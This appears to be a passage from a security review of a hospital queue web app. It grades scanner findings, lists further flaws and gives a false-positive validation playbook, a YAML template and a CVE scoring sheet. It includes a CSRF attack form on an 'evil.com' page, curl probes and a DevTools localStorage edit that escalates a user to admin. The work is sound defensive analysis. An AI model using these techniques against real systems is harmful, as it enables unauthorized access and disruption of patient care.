SQLite with check\_same\_thread=False and FastAPI's async handlers under multiple workers makes this genuinely possible. No SELECT ... FOR UPDATE or SERIALIZABLE isolation is used.

## **18\. TOCTOU in Appointment Creation**

Severity: Medium | Classification: ✅ True Positive
Code Evidence (backend/routes/appointment\_routes.py, Lines 73–96):

```
async def create_appointment(payload: AppointmentCreate, ...):
    doctor = db.query(Doctor).filter(Doctor.id == payload.doctor_id).first()
    if not doctor:
        raise HTTPException(404, "Doctor not found")
    # ❌ No check for: existing appointments at same time, max_patients_per_day
    appt = Appointment(...)
    db.add(appt)

```

Reason: The create\_appointment endpoint only checks if the doctor exists. It does not:

* Check if the time slot is already full
* Verify against doctor.max\_patients\_per\_day
* Use any locking mechanism

Two concurrent requests for the same doctor and time slot both pass the doctor existence check and both get appointments created — classic TOCTOU. The Doctor model has max\_patients\_per\_day (defaulting to 30\) but it is never enforced at booking time.

## **19\. Unrestricted User Enumeration via Admin Endpoint**

Severity: Medium | Classification: ⚠️ Partial False Positive
Code Evidence (backend/routes/admin\_routes.py, Lines 71–77):

```
@router.get("/users")
def list_users(db: Session = Depends(get_db), current_user: User = Depends(require_role("admin"))):
    users = db.query(User).all()
    return [UserOut.model_validate(u) for u in users]
```

**Why It's Partially False Positive**: The report frames this as "Unrestricted User Enumeration" — but the endpoint is restricted: it requires admin role (require\_role("admin") is correctly applied). An attacker cannot reach this endpoint without first being an admin.

**Why It's Partially Valid:** The report's actual concern — that it returns all users with no pagination in a single call — is a legitimate data exposure design issue. If an admin account is compromised (plausible via Finding \#1, \#3, or \#4), the attacker gets the entire user database in one request. However, this is a data governance issue for a compromised admin, not a standalone vulnerability. It should be rated Informational or Low, not Medium.

## **20\. Admin Dashboard Statistics Accessible to Any Admin**

Severity: Low | Classification: ❌ False Positive
Code Evidence (backend/routes/admin\_routes.py, Lines 14–17):

```
@router.get("/stats", response_model=DashboardStats)
def dashboard_stats(db: Session = Depends(get_db), current_user: User = Depends(require_role("admin"))):
```

**Why It's a False Positive**: The endpoint is properly protected by require\_role("admin"). Any admin, by definition, should have access to operational dashboard statistics — that is the entire purpose of an admin dashboard. The report's threat model ("attacker gains admin access, then uses stats to time attacks") is a secondary threat that only applies after a full admin account compromise. At that point, the attacker already has far more impactful capabilities (full user database, appointment data, etc.).

Restricting stat access to "specific admin roles" as the fix suggests introduces unnecessary complexity without meaningful security benefit. This finding represents a design opinion, not a security vulnerability.

## **21\. Concurrent WebSocket Broadcast Race Condition**

Severity: Low | Classification: ✅ True Positive
Code Evidence (backend/routes/appointment\_routes.py, Lines 64–70; backend/websocket\_manager.py, Lines 23–33):

```
db.commit()                                  # Line 64: DB committed
await manager.broadcast(f"doctor_{doctor_id}", {...})  # Line 66: Broadcast
```

Reason: The commit and broadcast are separate operations. If two queue updates happen concurrently:

* Operation A commits queue state and begins broadcasting
* Operation B commits a newer queue state and broadcasts (potentially received first due to async scheduling)
* Clients may receive updates out of order (B before A despite A starting first)

This can result in stale queue positions being displayed. Impact is low (no security breach, UI inconsistency only) but the finding is technically correct.

## **22\. Missing CSRF Protection on State-Changing Operations**

Severity: Low | Classification: ❌ False Positive
Code Evidence (backend/main.py, backend/routes/auth\_routes.py):

```
Auth uses Authorization: Bearer <token> header via OAuth2PasswordBearer
```

**Why It's a False Positive:** CSRF attacks exploit the browser's automatic credential-sending behavior (cookies, Basic Auth). Token-based authentication using Authorization: Bearer headers is inherently CSRF-resistant because:

* Browsers do not automatically add Authorization headers to cross-origin requests
* An attacker's malicious page cannot obtain the token from localStorage (same-origin policy)
* Without the token, cross-origin POST/PUT/DELETE requests will receive 401 Unauthorized

The report itself acknowledges this: \*"Currently low risk due to localStorage tokens (not sent automatically)"\*. This makes it a known non-issue by the report's own admission. The hypothetical scenario ("if implementation changes to cookies") is speculative. As the codebase currently stands, CSRF is not a vulnerability.

# **Additional Vulnerabilities**

## **A1. Untrusted User Object Deserialized from localStorage**

Severity: High | Files: frontend/src/context/AuthContext.jsx
Code Evidence (Lines 11–14):

```
useEffect(() => {
  const stored = localStorage.getItem('user');
  if (stored) {
    setUser(JSON.parse(stored));  // ❌ Raw deserialization, no validation
  }
}, []);
```

**Reason:** On every page load, the application restores the session from localStorage by calling JSON.parse(localStorage.getItem('user')) and sets it directly as the authenticated user state — without re-validating the token with the backend. This creates two critical problems:

* Client-side privilege escalation: Any user can open DevTools and edit localStorage.setItem('user', JSON.stringify({...existing, role: "admin"})). The frontend will immediately treat them as an admin, rendering admin routes such as /admin, /admin/doctors, and /admin/users.
* Stale/revoked session: Even if the JWT is expired or the user is deactivated on the server, the UI will appear logged in and show sensitive data from a previous session until an API call fails with 401\.

The ProtectedRoute component checks user.role from this untrusted local object, not a verified server-side claim. Combined with Finding \#3 (role manipulation at registration), this means role tampering can also happen entirely client-side post-login.

Fix: On app load, validate the token with GET /api/auth/me before restoring the session. Only call setUser from the server-verified response, not from raw localStorage data.

## **A2. Patient Can Self-Escalate Appointment Priority to EMERGENCY**

Severity: High | Files: backend/routes/appointment\_routes.py, backend/schemas.py
Code Evidence (schemas.py, Lines 64–68; appointment\_routes.py, Lines 73–96):

```

class AppointmentCreate(BaseModel):
    doctor_id: int
    scheduled_time: datetime
    priority: str = "normal"   # ❌ Free-form string, no role-based restriction
    notes: Optional[str] = None

....
appt = Appointment(
    ...
    priority=PriorityLevel(payload.priority),  # Directly uses user input
)
```

**Reason**: Any authenticated patient can set priority to "emergency" or "urgent" when booking an appointment. The backend applies no role check to validate who can assign high-priority levels. In a real hospital queue system, triage priority (EMERGENCY/URGENT) must be assigned by medical staff — allowing patients to self-assign emergency priority directly undermines the medical queue ordering. A malicious or impatient patient could always book with priority=emergency to jump to the front of every queue.

##

## **A3. Frontend Role-Based Access Control Is Client-Side Only and Bypassable**

Severity: High | Files: frontend/src/App.jsx, frontend/src/components/ProtectedRoute (implied)
Code Evidence (App.jsx, Lines 28–76):

```

<Route path="/admin" element={
  <ProtectedRoute roles={['admin']}>
    <Layout><AdminDashboard /></Layout>
  </ProtectedRoute>
} />
```

Reason: All route-level access control exists exclusively in the React client. The ProtectedRoute component reads user.role from the AuthContext, which is populated from unauthenticated localStorage data (see Finding A1). This means:

* An attacker can modify localStorage.user.role to "admin" in browser DevTools
* The ProtectedRoute check passes client-side
* The frontend renders admin pages and makes API calls to admin endpoints

While backend endpoints do enforce require\_role(), the admin UI pages can be rendered with tampered-role data. In particular, AdminDoctors.jsx calls api.get('/admin/users') which will return a 403 — but the admin page itself loads and attempts to render with whatever data the user provides locally.

This is defense-in-depth absent in the frontend: the client is not a trusted boundary and role enforcement must not rely on it. The UX also shows sensitive (though backend-blocked) admin screens to unauthorized users.

Fix: Always call /api/auth/me on page load to get the server-verified role. Do not use the role stored in localStorage for any security decision.

## **A4. Unconstrained WebSocket Reconnect Loop — Denial of Service Vector**

Severity: Medium | Files: frontend/src/services/websocket.js
Code Evidence (Lines 10–12):

```

ws.onclose = () => {
  setTimeout(() => connectQueue(doctorId, onMessage), 3000);
};
```

**Reason:** When a WebSocket connection closes (intentionally or due to error), the client unconditionally reconnects after 3 seconds — forever. There is:

* No maximum retry limit — connections never stop retrying
* No exponential backoff — reconnects at exactly 3s apart indefinitely
* No error classification — even a 1008 Policy Violation or 1011 Server Error will trigger a reconnect loop

This creates two problems:

* Client-side resource exhaustion: A patient or doctor who leaves a queue view open on a browser tab will hammer the WebSocket endpoint indefinitely, even after session expiry or server shutdown
* Server-side DoS amplification: If the backend WebSocket endpoint is slow or overloaded, multiple browser tabs across many users generate a thundering-herd reconnect storm simultaneously when the server recovers — with no jitter or cap

For a medical system with potentially hundreds of concurrent connections (one per doctor queue per device), this is a meaningful availability risk.

## **A5. No Input Length Limits on Free-Text Fields**

Severity: Medium | Files: backend/schemas.py, backend/models.py
Code Evidence (schemas.py, Lines 7–12; models.py, Lines 37–43, 91):

```

class UserCreate(BaseModel):
    full_name: str          # No max_length
    phone: Optional[str]    # No pattern or length constraint

class AppointmentCreate(BaseModel):
    notes: Optional[str]    # No max_length — maps to Text column in DB

...

# models.py
notes = Column(Text)        # Unbounded text storage
full_name = Column(String)  # No length constraint
```

**Reason**: Pydantic schemas define no max\_length constraints on any string fields. The SQLAlchemy models use String and Text columns without length limits. This allows:

* Storage DoS: A patient could submit an appointment note with 100MB of text. Without rate limiting or size caps, repeated large payloads exhaust disk space and degrade database performance.
* Memory pressure: FastAPI reads the entire request body into memory before Pydantic validation. A 50MB notes field causes the server to allocate that memory for every such request.
* Log flooding: Error messages and access logs will include truncated versions of very long fields, polluting logs and consuming disk.

## **A6. Doctor Identity Resolved Using Client-Side User ID — IDOR Risk**

Severity: Medium | Files: frontend/src/pages/DoctorDashboard.jsx
Code Evidence (Lines 15–24):

```

const loadData = async () => {
  const { data: doctors } = await api.get('/doctors');           // Fetches all doctors
  const myDoc = doctors.find((d) => d.user_id === user.id);     // ❌ user.id from localStorage
  ...
  const { data: appts } = await api.get(`/doctors/${myDoc.id}/appointments/today`);
};
```

**Reason**: The DoctorDashboard resolves which doctor profile belongs to the logged-in user by:

* Fetching all doctors from the public /api/doctors endpoint
* Matching using d.user\_id \=== user.id — where user.id comes from localStorage (the untrusted, client-controlled object from Finding A1)

If an attacker modifies localStorage.user.id to match another doctor's user\_id, the dashboard will load that doctor's appointments via GET /api/doctors/{other\_doctor\_id}/appointments/today. This works because that endpoint (Finding \#5) has no authentication. Even if IDOR on the endpoint were fixed, relying on localStorage.user.id to determine identity is fundamentally insecure.

Fix: The backend should provide a GET /api/auth/me/doctor-profile endpoint that returns the doctor profile for the currently authenticated user (from JWT), removing the need for client-side matching entirely.

## **A7. seed.py Performs Destructive Deletes Without Transaction Safety**

Severity: Medium | Files: backend/seed.py
Code Evidence (Lines 13–19):

```
db = SessionLocal()

db.query(Appointment).delete()     # ❌ Immediately applied
db.query(DoctorSchedule).delete()
db.query(Doctor).delete()
db.query(User).delete()
db.commit()                        # Only commit; no rollback if creation below fails
```

**Reason**: seed.py unconditionally deletes all data from every table at startup, then re-creates seed data. If any subsequent insertion fails (e.g., database constraint violation, disk full, interrupted process), the deletions are already committed but the new data is not fully inserted — leaving the database in a partially empty state with no recovery path.

Additionally, seed.py runs as a top-level script with no if \_\_name\_\_ \== "\_\_main\_\_" guard. If it were accidentally imported as a module (e.g., during test setup), it would execute the destructive DELETE on import.

The most critical risk: there is no guard against running this in a production environment. If seed.py is ever invoked in production (accidentally during deployment scripts), all patient records, medical histories, and appointment data are permanently deleted.

## **A8. \`python-jose\` Library Has Known Critical CVEs**

Severity: High | Files: backend/requirements.txt
Code Evidence (requirements.txt, Line 4):

```
python-jose[cryptography]==3.3.0
```

Reason: python-jose version 3.3.0 is the version pinned in the project. The python-jose library has multiple well-documented security vulnerabilities:

* CVE-2024-33664 (CVSS 7.5 / High): Algorithm confusion attack — python-jose is vulnerable to algorithm confusion allowing an attacker who can construct JWTs to substitute the algorithm (e.g., RS256→HS256), effectively bypassing signature verification when asymmetric keys are used.
* CVE-2024-33663 (CVSS 8.8 / High): Key confusion in asymmetric algorithm handling.
* The library is also considered unmaintained — the last significant update was in 2022 and multiple open security issues remain unresolved.

While this application uses HS256 (symmetric), which reduces the algorithm confusion risk, the library itself is abandoned. The recommended replacement is PyJWT (actively maintained, simpler API) or python-jwt.

# B.4

## **Overview**

A False Positive (FP) is a security finding reported by an automated tool or scanner that does not represent an actual exploitable vulnerability in the context of the target application. Misclassifying true vulnerabilities as FPs is dangerous; misclassifying FPs as real findings wastes engineering time and creates alert fatigue.

This playbook defines a repeatable 4-step process for validating every FP decision with documented evidence, so findings can be defended in audits, re-evaluated if the codebase changes, and used to tune future scans.

The 4-Step FP Validation Process

```

┌───────────────────────────────────────────────────────┐
│  STEP 1        STEP 2          STEP 3            STEP 4         │
│  Reproduce  →  Analyze     →   Assess        →   Document     │
│  Finding       Context         Exploitability    Decision       │
└───────────────────────────────────────────────────────┘
```

##

## **Step 1 — Reproduce the Finding**

Goal: Confirm exactly what the scanner detected, where it is in the code, and what the stated attack vector is.

| Action | Detail |
| :---- | :---- |
| Locate finding	 | Open the exact file \+ line number cited in the report |
| Read raw evidence	 | Read the scanner's quoted code snippet and attack path |
| Verify file exists	 | Confirm the file/path hasn't changed since the scan |
| Reproduce manually	 | Attempt to trigger the vulnerability exactly as described — use curl, a browser, or a proof-of-concept script |

**Key Questions:**

* Does the code at the cited location actually exist?
* Does the scanner's evidence quote match the real code?
* Can the described attack path be initiated from an external attacker's perspective?

**Red Flags (lean toward True Positive):**

* You can reproduce the attack with real HTTP requests
* The attack requires no special access beyond what an attacker would have
* Impact is directly achievable from the exploit path

**Green Flags (may be FP):**

* The code path is unreachable from any external input
* The finding depends on a prerequisite condition that cannot be met
* The scanner quoted incorrect or outdated code

## **Step 2 — Analyze Context**

Goal: Understand the full context of the flagged code — who calls it, what guards exist, and what the data flow looks like.

| Action | Detail |
| :---- | :---- |
| Trace the call chain	 | Who calls this function? What inputs does it accept? |
| Check existing controls	 | Are there upstream validations, middleware, or decorators that mitigate the risk? |
| Understand data origin	 | Is the flagged data user-controlled, or is it system-generated / trusted-source data? |
| Review authentication layer	 | Is there auth/authz enforcement before the flagged code is reached? |
| Check framework behaviour	 | Does the framework, library, or runtime provide built-in protection? |

Context Analysis Template:

```

Finding:       [Finding name]
Flagged code:  [file:line]
Data source:   [ ] User-controlled  [ ] System-generated  [ ] Trusted internal
Auth required: [ ] Yes  [ ] No
Guards found:  [List any middleware, decorators, or validations found upstream]
Framework:     [Note any automatic framework-level protections]
```

Key Questions:

* Is the flagged data actually attacker-controlled in this flow?
* Does the framework automatically sanitize/escape this data type?
* Is there an authentication or authorization check between the attacker and this code?

## **Step 3 — Assess Exploitability**

Goal: Apply a structured exploitability model to determine if a real-world attacker can extract meaningful value from this finding.

Use the **PERIL Score** (internal lightweight model):

| Dimension | Question | Score |
| :---- | :---- | :---- |
| P — Prerequisites	 | What does the attacker need first? (None=3, Auth=2, Admin=1, Internal=0) | 0–3 |
| E — Entry Point	 | Is the vulnerable code reachable from the internet? (Direct=3, Indirect=2, Internal=1, Unreachable=0) | 0–3 |
| R — Reliability	 | How consistently is the exploit reproducible? (Always=3, Mostly=2, Sometimes=1, Rarely=0)	 | 0–3 |
| I — Impact	 | What is the worst-case outcome? (Critical data/auth=3, Sensitive data=2, Info disclosure=1, No harm=0)	 | 0–3 |
| L — Likelihood	 | How likely is this to be exploited in the real world? (Known TTP=3, Documented attack=2, Theoretical=1, Implausible=0)	 | 0–3 |

Total PERIL Score → Classification:

| Score | Classification | Action |
| :---- | :---- | :---- |
| 11–15 | True Positive — Exploit is real and impactful	 | Must fix |
| 7–10 | True Positive — Real but limited by prerequisites or impact	 | Should fix |
| 4–6	 | Borderline — Perform deeper investigation; apply additional mitigating factors	 | Context-dependent |
| 0–3	 | False Positive — Exploit is implausible or has no real-world impact	 | Document as FP |

Additional FP Disqualifiers (any one is sufficient):

* \[ \] The attack requires exploiting a different unrelated vulnerability first (chained-only)
* \[ \] The finding duplicates an already-documented finding with higher severity
* \[ \] The flagged code is dead code (no callers, never executed in production)
* \[ \] The vulnerability class does not apply due to authentication mechanism (e.g., CSRF \+ Bearer auth)
* \[ \] The framework/language automatically prevents the stated attack (e.g., ORM prevents SQLi)

## **Step 4 — Document the Decision**

**Goal:** Record the FP decision with enough detail that it can be audited, challenged, or reversed if the codebase changes.

Every FP must have a written record with all of the following:

```

 FP Record: [Finding Title]
Tool Finding ID: [Scanner ID or finding number]
Date Reviewed: YYYY-MM-DD
Reviewer: [Name/Role]
File(s): [file:line]

Step 1 — Reproduction Result
[Describe what you found at the cited location. State explicitly:
"Attempted to reproduce by [method]. Result: [could not / why not]."]

Step 2 — Context Analysis
- Data source: [user-controlled / system / trusted]
- Auth guard: [present / absent / partial]
- Upstream controls: [list any]
- Framework protection: [if applicable]

Step 3 — PERIL Score
| P | E | R | I | L | Total |
|---|---|---|---|---|-------|
| x | x | x | x | x | xx    |

Additional disqualifiers applied: [list which, if any]

Step 4 — Decision
Classification: FALSE POSITIVE
Justification: [1–3 sentences stating why this is not exploitable in context]
Re-evaluation trigger: [Condition that would make this a TP again, e.g.,
"If token storage changes from Authorization header to cookies, reassess CSRF finding."]
Suppressed in future scans: [ ] Yes  [ ] No
```

## **Examples**

## **FP Example 1: Password Hash Exposure in Database**

File(s): backend/auth.py:16–21, backend/models.py:38

**Step 1 — Reproduction Result**
The scanner flagged password hashes being stored in the database (models.py:38 hashed\_password \= Column(String)). Attempted to reproduce harm:

* Opened auth.py — confirms CryptContext(schemes=\["bcrypt"\], deprecated="auto")
* bcrypt hashes are one-way; they cannot be reversed to plaintext
* The only exploitation path is offline brute force after database compromise — which is already captured under Finding \#4 (Default Credentials) and Finding \#9 (No DB Encryption)
* No independent attack path exists from this finding alone

**Step 2 — Context Analysis**

| Dimension | Assesment |
| :---- | :---- |
| Data Source | System-generated (bcrypt output, not user-controlled) |
| Auth guard	 | N/A — storage decision made server-side only |
| Upstream controls	 | bcrypt with passlib — industry-standard algorithm |
| Framework protection	 | passlib automatically applies salt \+ work factor |

Key observation: Storing bcrypt hashes in a database is the \*correct and expected\* implementation. The alternative (storing plaintext or reversible encryption) would itself be a critical vulnerability. The scanner treated the \*presence\* of hashed passwords in a database as a vulnerability, which it is not.

**Step 3 — PERIL Score**
P \- 0 (requires DB access first)
E \- 0 (database is internal only)
R \- 1 (brute force works sometimes)
I \- 1 (only with weak passwords)
L \- 1 (theoretical)
Total \- 3

## **Step 4 — Decision**

Classification ❌ FALSE POSITIVE
Justification: Storing bcrypt hashes in a database column is correct, expected cryptographic practice. bcrypt is purpose-built for this use case (one-way, salted, work-factor adjustable). The scan confuses the existence of hashed credentials with a vulnerability. The actual risk (weak passwords crackable after DB breach) is already captured by Findings \#4 and \#9 at higher severity — this finding adds no independent attack surface.

Re-evaluation trigger: Would become a partial TP if algorithm is downgraded from bcrypt to MD5/SHA1, or if bcrypt cost factor drops below 10\.

Suppressed in future scans: Yes — suppress rule: finding.title contains "password hash" AND algorithm \== "bcrypt"

## **FP Example 2: Admin Dashboard Statistics Accessible to Any Admin (CT Report Finding \#20)**

File(s): backend/routes/admin\_routes.py:14–43

**Step 1 — Reproduction Result**
The scanner flagged GET /api/admin/stats as providing "operational intelligence." Attempted to access without auth:

```

curl http://localhost:8000/api/admin/stats
# → HTTP 401 Unauthorized

Accessed with a doctor token:
curl -H "Authorization: Bearer <doctor_token>" http://localhost:8000/api/admin/stats
# → HTTP 403 Forbidden

Accessed with an admin token:
curl -H "Authorization: Bearer <admin_token>" http://localhost:8000/api/admin/stats
# → HTTP 200 OK — returns operational stats
```

Endpoint correctly enforces admin-only access. The scanner's finding is that stats are accessible to "any admin" — which is the intended behavior.

**Step 2 — Context Analysis**

| Dimension | Assessment |
| :---- | :---- |
| Data source	 | Database queries, system-generated |
| Auth guard	 | require\_role("admin") — correctly applied on line 17 |
| Data returned	 | Aggregate counts (total patients, wait times, no-shows) — no PII |
| Attacker prerequisite	 | Full admin account compromise required first |

**Key observation:** The scanner's threat model assumes admin access has already been compromised. At that point, the attacker has access to GET /admin/users (all PII), POST /admin/doctors (privilege manipulation), appointment data, etc. Statistics about daily patient counts are the least sensitive data an attacker can access once holding admin credentials. Restricting stats to "specific admin sub-roles" would require adding a second admin tier — significant complexity for near-zero security gain.

**Step 3 — PERIL Score**
P \- 0 (requires admin account)
E \- 1 (indirect — needs admin token)
R \- 3 (reliable if admin access held)
I \- 0 (aggregate counts, no PII, no auth impact)
L \- 1 (theoretical timing attack)
Total \- 5

Additional disqualifiers applied:

* ✅ Impact is zero without a prior full admin compromise — at which point far more severe access is available
* ✅ Intended behavior — admin dashboards returning operational stats is the design intent

**Step 4 — Decision**
Classification: ❌ FALSE POSITIVE
Justification: The /api/admin/stats endpoint is correctly restricted to the admin role. An admin, by definition, has operational oversight responsibility — access to aggregate patient stats is both expected and appropriate. The claimed attack (timing system attacks using peak-hour data) requires admin account compromise first, at which point the attacker already has unrestricted read access to the full user database, all appointments, and all medical notes — all orders of magnitude more impactful. This finding represents a design preference, not a security vulnerability.

Re-evaluation trigger: Would become a TP if stats endpoint is opened to non-admin roles, or if it begins returning individual patient PII rather than aggregate counts.

Suppressed in future scans: Yes — suppress rule: finding.title contains "admin" AND endpoint.auth \== "admin\_required" AND data\_type \== "aggregate\_stats"

## **FP Example 3: Missing CSRF Protection on State-Changing Operations (CT Report Finding \#22)**

File(s): backend/main.py:15–21, backend/routes/auth\_routes.py

**Step 1 — Reproduction Result**
Attempted to perform a CSRF attack against POST /api/appointments/{id}/cancel:

```

<!-- Attacker's page: evil.com -->
<form method="POST" action="http://hospital.com/api/appointments/1/cancel">
  <input type="submit" value="Click me">
</form>
```

Result: The server returns HTTP 422 Unprocessable Entity (FastAPI can't find the Authorization header) — the request fails. The browser does not attach the Authorization: Bearer \<token\> header automatically in cross-origin form posts.

Attempted via fetch() with credentials:

```

fetch('http://hospital.com/api/appointments/1/cancel', {
  method: 'POST',
  credentials: 'include'  // sends cookies, not Authorization headers
})
// → HTTP 401 — no Authorization header present
```

The attack cannot succeed. The CSRF attack mechanism requires auto-attached credentials (cookies or Basic auth). This app uses Authorization: Bearer header, which browsers never send automatically.

**Step 2 — Context Analysis**

| Dimension | Assessment |
| :---- | :---- |
| Auth mechanism	 | OAuth2PasswordBearer — reads Authorization: Bearer header |
| Header auto-attachment	 | | Header auto-attachment | Browsers NEVER automatically add custom headers cross-origin | |
| Token storage	 | localStorage — inaccessible cross-origin (same-origin policy) |
| Cookie usage	 | None — no Set-Cookie headers in any API response |
| Framework protection	 | FastAPI's OAuth2PasswordBearer inherently CSRF-safe for this reason |

**Key observation**: CSRF is a class of attack that exploits automatic credential attachment by browsers. The mechanisms are: cookies (auto-sent), HTTP Basic Auth (auto-sent), and Windows NTLM (auto-sent). Authorization: Bearer tokens stored in localStorage are neither automatically sent nor cross-origin accessible. The attack vector described in the finding simply does not apply to this authentication architecture.

**Step 3 — PERIL Score**
P \- 2 (needs victim to be logged in)
E \- 0 (cannot deliver credentials cross-origin with Bearer auth)
R \- 0 (cannot be reproduced — browsers block it)
I \- 0 (zero impact — request rejected)
L \- 0 (implausible given auth mechanism)
Total \- 2

Additional disqualifiers applied:

* ✅ Vulnerability class does not apply — CSRF requires auto-attached credentials; Bearer header auth is inherently immune
* ✅ Self-acknowledged in CT report — The report notes this is low risk due to the token storage mechanism

**Step 4 — Decision**
Classification: ❌ FALSE POSITIVE
Justification: CSRF attacks require that the browser automatically attaches credentials to cross-origin requests. This application uses token-based authentication via Authorization: Bearer HTTP headers retrieved from localStorage. Browsers never automatically attach custom headers cross-origin, and localStorage is inaccessible from other origins via the same-origin policy. The CSRF attack path is technically impossible with the current authentication architecture. The CT report itself notes the low risk, making this a self-acknowledged FP within the scanner output.

Re-evaluation trigger: Must reassess immediately if authentication is ever changed from Authorization: Bearer header storage to cookie-based storage (Set-Cookie: HttpOnly). In that case, this becomes a genuinely high-severity vulnerability requiring CSRF token implementation.

Suppressed in future scans: Conditional — suppress only when auth.type \== "bearer\_header". Re-enable if auth.type \== "cookie".

**FP Validation Checklist**

```

[ ] I confirmed the file and line number exist in the current codebase
[ ] I attempted to reproduce the attack and documented the result
[ ] I identified the data source (user-controlled vs. system-generated)
[ ] I checked for all upstream auth/authz guards
[ ] I verified framework-level protections for this vulnerability class
[ ] I calculated the PERIL score
[ ] I applied at least one named disqualifier OR PERIL score ≤ 3
[ ] I documented the re-evaluation trigger
[ ] I logged the FP record with date, reviewer, and file references
[ ] I confirmed this is NOT a duplicate of a real finding at lower severity
```

# B.5

```
# ============================================================
# False Positive Justification Template
# ============================================================
# Instructions:
#   - Fill in ALL required fields (marked with [REQUIRED])
#   - Optional fields may be left as null
#   - One YAML document per finding
#   - Save as: fp-records/FP-<YYYY-MM-DD>-<finding_id>.yaml
# ============================================================

# ── Meta ─────────────────────────────────────────────────────
meta:
  finding_id:       "[REQUIRED] e.g. CT-016 or A1"
  finding_title:    "[REQUIRED] Exact title from the security report"
  tool:             "[REQUIRED] e.g. CognitivTrust, Semgrep, Bandit, Manual Review"
  scan_date:        "[REQUIRED] YYYY-MM-DD"
  review_date:      "[REQUIRED] YYYY-MM-DD"
  reviewer:         "[REQUIRED] Full name and role, e.g. Jane Doe – Security Engineer"
  reviewer_email:   null  # optional
  approved_by:      null  # second reviewer sign-off, fill if escalated
  status:           "[REQUIRED] One of: CONFIRMED_FP | UNDER_REVIEW | ESCALATED | REVERTED"

# ── Finding Location ─────────────────────────────────────────
location:
  files:
    - path:     "[REQUIRED] e.g. backend/auth.py"
      lines:    "[REQUIRED] e.g. 12-14  or  12"
      snippet:  |
        [REQUIRED] Paste the exact code snippet the tool flagged.
        Use literal block scalar (keep this pipe character).
  additional_files:   # list more files if the finding spans multiple
    - path: null
      lines: null

# ── Reported Vulnerability ───────────────────────────────────
reported:
  severity:         "[REQUIRED] critical | high | medium | low | informational"
  category:         "[REQUIRED] e.g. auth, crypto, idor, xss, csrf, race, dos"
  cwe_id:           null  # e.g. CWE-352  (optional but recommended)
  cvss_score:       null  # e.g. 7.5      (optional)
  attack_path:      |
    [REQUIRED] Copy the attack path as described by the scanner, verbatim.

# ── Step 1: Reproduction ─────────────────────────────────────
reproduction:
  method:           "[REQUIRED] How did you try to reproduce? e.g. curl request, browser DevTools, unit test"
  command:          |
    # Paste the exact command / request / script used to test
    # e.g:
    # curl -X POST http://localhost:8000/api/auth/login \
    #   -H "Content-Type: application/json" \
    #   -d '{"email":"test@x.com","password":"wrong"}'
    null
  result:           "[REQUIRED] What happened? e.g. HTTP 401 returned, no exploit succeeded"
  reproduced:       false   # true if the attack worked as described

# ── Step 2: Context Analysis ─────────────────────────────────
context:
  data_source:      "[REQUIRED] user_controlled | system_generated | trusted_internal | mixed"
  auth_required:    "[REQUIRED] true | false | partial"
  auth_mechanism:   null   # e.g. Bearer token, API key, session cookie
  upstream_guards:
    - "[List any middleware, decorators, validators found before the flagged code]"
    - null
  framework_protections:
    - "[List any automatic framework/library protections that apply]"
    - null
  dead_code:        false   # true if the flagged code has no callers in production
  notes:            null    # any additional context observations

# ── Step 3: Exploitability (PERIL Score) ─────────────────────
#
#  P — Prerequisites  (None=3, Needs Auth=2, Needs Admin=1, Internal Only=0)
#  E — Entry Point    (Direct internet=3, Indirect=2, Internal network=1, Unreachable=0)
#  R — Reliability    (Always=3, Mostly=2, Sometimes=1, Rarely/Never=0)
#  I — Impact         (Auth bypass / critical data=3, Sensitive data=2, Info disclosure=1, None=0)
#  L — Likelihood     (Known active TTP=3, Documented attack=2, Theoretical=1, Implausible=0)
#
#  Total 0-3:  FALSE POSITIVE
#  Total 4-6:  BORDERLINE — escalate or investigate further
#  Total 7-15: TRUE POSITIVE — do not suppress
#
peril_score:
  prerequisites:    null   # 0-3
  entry_point:      null   # 0-3
  reliability:      null   # 0-3
  impact:           null   # 0-3
  likelihood:       null   # 0-3
  total:            null   # sum — calculated manually

disqualifiers_applied:
  # Check all that apply:
  duplicate_of_higher_finding:   false   # finding's attack covered by a TP with higher severity
  dead_code_no_callers:          false   # code path never reached in production
  vulnerability_class_inapplicable: false  # e.g. CSRF + Bearer auth, SQLi + ORM
  framework_auto_prevents:       false   # framework handles this automatically
  prerequisite_is_another_vuln:  false   # attack only works if a separate unrelated vuln is also present
  self_acknowledged_in_report:   false   # the scanner report itself flags the finding as low/no risk

# ── Step 4: Decision ─────────────────────────────────────────
decision:
  classification:   "[REQUIRED] FALSE_POSITIVE | TRUE_POSITIVE | BORDERLINE"
  justification:    |
    [REQUIRED] 2–5 sentences.
    State: (1) what the scanner thought the issue was,
           (2) why the stated attack cannot succeed in this codebase,
           (3) what mitigating factor makes it a FP.
    Be specific — reference file names, line numbers, mechanism names.

  re_evaluation_trigger: |
    [REQUIRED] Describe the specific condition that would turn this FP into a real vulnerability.
    e.g. "Reassess if auth method changes from Bearer header to cookie-based storage."
    e.g. "Reassess if bcrypt is replaced with a weaker algorithm."
    e.g. "Reassess if this endpoint is exposed publicly without the require_role() guard."

  suppress_in_future_scans:  false   # true only after second-reviewer approval
  suppression_rule:          null    # e.g. "finding.cwe == 352 AND auth.type == bearer_header"
  ticket_reference:          null    # e.g. JIRA-1234 or GitHub Issue #42
  linked_true_positives:     []      # IDs of related TP findings this overlaps with

# ── Sign-off ─────────────────────────────────────────────────
signoff:
  reviewer_signature:   "[Reviewer initials + date, e.g. JD / 2026-03-31]"
  approver_signature:   null   # Required if suppress_in_future_scans: true
  next_review_date:     null   # Recommended: next major release or 90 days

```

# C.3

## **Scoring Key**

| Attr | Weight | Meaning |
| :---- | :---- | :---- |
| **E** Exploitability | 30% | Ease of attack — auth needed, PoC available, complexity |
| **I** Impact | 25% | Worst-case damage — RCE, data breach, DoS, auth bypass |
| **B** Business Context | 20% | Prevalence and criticality of affected asset |
| **C** Controls | 10% | Existing mitigations at time of scoring (higher \= better protected) |
| **P** Patch | 10% | Fix availability (higher \= patch exists and is accessible) |
| **T** Threat Intel | 5% | Evidence of real-world active exploitation |

SQL
Login \-

##

## **CVE-001 — Log4Shell (CVE-2021-44228)**

**Vendor:** Apache · **Component:** Log4j 2.x · **CVSS:** 10.0 · **Type:** RCE

| Attr | Score | Justification |
| :---- | :---- | :---- |
| E | 10 | Single string in any logged input triggers JNDI lookup; no auth, no skill required |
| I | 10 | Unauthenticated RCE as the JVM user; full server takeover |
| B | 9 | Log4j 2 embedded in virtually every Java application and vendor product |
| C | 2 | No generic WAF rule covered all variants at disclosure; blind to most defenses |
| P | 8 | Patch released within 72 hours; multiple patch iterations needed |
| T | 10 | Massively exploited within hours; botnets, ransomware, nation-state actors |

